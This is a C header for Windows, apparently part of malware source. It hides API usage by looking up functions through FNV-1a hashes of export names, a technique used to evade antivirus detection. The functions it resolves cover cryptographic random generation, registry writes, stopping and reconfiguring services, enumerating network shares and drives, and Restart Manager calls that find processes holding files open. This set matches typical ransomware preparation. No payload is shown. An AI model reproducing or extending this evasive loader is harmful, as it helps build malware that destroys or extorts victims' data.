#pragma once
#include <windows.h>
#include <winsvc.h>
#include <lm.h>
#include <winnetwk.h>
#include <restartmanager.h>
static unsigned _h32(const char* s){ unsigned x=2166136261u; while(*s){ x^=(unsigned char)*s++; x*=16777619u; } return x; }
static void* _fn(unsigned hh, const WCHAR* m){ static unsigned kh[64]; static void* kv[64]; static int kn; int i; for(i=0;i<kn;i++) if(kh[i]==hh) return kv[i]; HMODULE hm=GetModuleHandleW(m); if(!hm) hm=LoadLibraryW(m); void* r=0; if(hm){ BYTE* b=(BYTE*)hm; IMAGE_DOS_HEADER* ds=(IMAGE_DOS_HEADER*)b; IMAGE_NT_HEADERS* nt=(IMAGE_NT_HEADERS*)(b+ds->e_lfanew); IMAGE_DATA_DIRECTORY* dd=&nt->OptionalHeader.DataDirectory[0]; if(dd->VirtualAddress){ IMAGE_EXPORT_DIRECTORY* e=(IMAGE_EXPORT_DIRECTORY*)(b+dd->VirtualAddress); DWORD* nm=(DWORD*)(b+e->AddressOfNames); WORD* od=(WORD*)(b+e->AddressOfNameOrdinals); DWORD* fx=(DWORD*)(b+e->AddressOfFunctions); for(i=0;i<(int)e->NumberOfNames;i++){ if(_h32((char*)(b+nm[i]))==hh){ r=(void*)GetProcAddress(hm,(LPCSTR)(ULONG_PTR)(e->Base+od[i])); break; } } } } if(kn<64){ kh[kn]=hh; kv[kn]=r; kn++; } return r; }
#define pCryptAcquireContextW ((BOOL (WINAPI*)(HCRYPTPROV*,LPCWSTR,LPCWSTR,DWORD,DWORD))_fn(0x71878BBD, L"advapi32.dll"))
#define pCryptGenRandom ((BOOL (WINAPI*)(HCRYPTPROV,DWORD,BYTE*))_fn(0xE7E6B48C, L"advapi32.dll"))
#define pCryptReleaseContext ((BOOL (WINAPI*)(HCRYPTPROV,DWORD))_fn(0x759BF757, L"advapi32.dll"))
#define pRegCreateKeyExW ((LONG (WINAPI*)(HKEY,LPCWSTR,DWORD,LPWSTR,DWORD,REGSAM,LPSECURITY_ATTRIBUTES,PHKEY,LPDWORD))_fn(0xECED0B92, L"advapi32.dll"))
#define pRegSetValueExW ((LONG (WINAPI*)(HKEY,LPCWSTR,DWORD,DWORD,const BYTE*,DWORD))_fn(0xC850F786, L"advapi32.dll"))
#define pRegCloseKey ((LONG (WINAPI*)(HKEY))_fn(0x1242154A, L"advapi32.dll"))
#define pOpenSCManagerA ((SC_HANDLE (WINAPI*)(LPCSTR,LPCSTR,DWORD))_fn(0xC181AC4D, L"advapi32.dll"))
#define pOpenServiceA ((SC_HANDLE (WINAPI*)(SC_HANDLE,LPCSTR,DWORD))_fn(0x71FF101B, L"advapi32.dll"))
#define pCloseServiceHandle ((BOOL (WINAPI*)(SC_HANDLE))_fn(0x2E47FE60, L"advapi32.dll"))
#define pControlService ((BOOL (WINAPI*)(SC_HANDLE,DWORD,LPSERVICE_STATUS))_fn(0xC13850B5, L"advapi32.dll"))
#define pChangeServiceConfigW ((BOOL (WINAPI*)(SC_HANDLE,DWORD,DWORD,DWORD,LPCWSTR,LPCWSTR,LPDWORD,LPCWSTR,LPCWSTR,LPCWSTR))_fn(0x03590407, L"advapi32.dll"))
#define pEnumDependentServicesA ((BOOL (WINAPI*)(SC_HANDLE,DWORD,LPENUM_SERVICE_STATUSA,DWORD,LPDWORD,LPDWORD))_fn(0x86E2923A, L"advapi32.dll"))
#define pQueryServiceStatusEx ((BOOL (WINAPI*)(SC_HANDLE,SC_STATUS_TYPE,LPBYTE,DWORD,LPDWORD))_fn(0x498CB79D, L"advapi32.dll"))
#define pNetShareEnum ((NET_API_STATUS (WINAPI*)(LPWSTR,DWORD,LPBYTE*,DWORD,LPDWORD,LPDWORD,LPDWORD))_fn(0xAAA1E9BA, L"netapi32.dll"))
#define pNetApiBufferFree ((NET_API_STATUS (WINAPI*)(LPVOID))_fn(0x240188F8, L"netapi32.dll"))
#define pWNetOpenEnumW ((DWORD (WINAPI*)(DWORD,DWORD,DWORD,LPNETRESOURCEW,LPHANDLE))_fn(0x97A622F5, L"mpr.dll"))
#define pWNetEnumResourceW ((DWORD (WINAPI*)(HANDLE,LPDWORD,LPVOID,LPDWORD))_fn(0x267781BD, L"mpr.dll"))
#define pWNetCloseEnum ((DWORD (WINAPI*)(HANDLE))_fn(0xDAABC9FE, L"mpr.dll"))
#define pWNetGetConnectionW ((DWORD (WINAPI*)(LPCWSTR,LPWSTR,LPDWORD))_fn(0xE09C8F34, L"mpr.dll"))
#define pRmStartSession ((DWORD (WINAPI*)(DWORD*,DWORD,LPWSTR))_fn(0x203C5910, L"rstrtmgr.dll"))
#define pRmRegisterResources ((DWORD (WINAPI*)(DWORD,UINT,LPCWSTR*,UINT,RM_UNIQUE_PROCESS*,UINT,LPCWSTR*))_fn(0x850B65F6, L"rstrtmgr.dll"))
#define pRmGetList ((DWORD (WINAPI*)(DWORD,UINT*,UINT*,RM_PROCESS_INFO*,LPDWORD))_fn(0xF8BCFF1C, L"rstrtmgr.dll"))
#define pRmEndSession ((DWORD (WINAPI*)(DWORD))_fn(0x02684A5F, L"rstrtmgr.dll"))
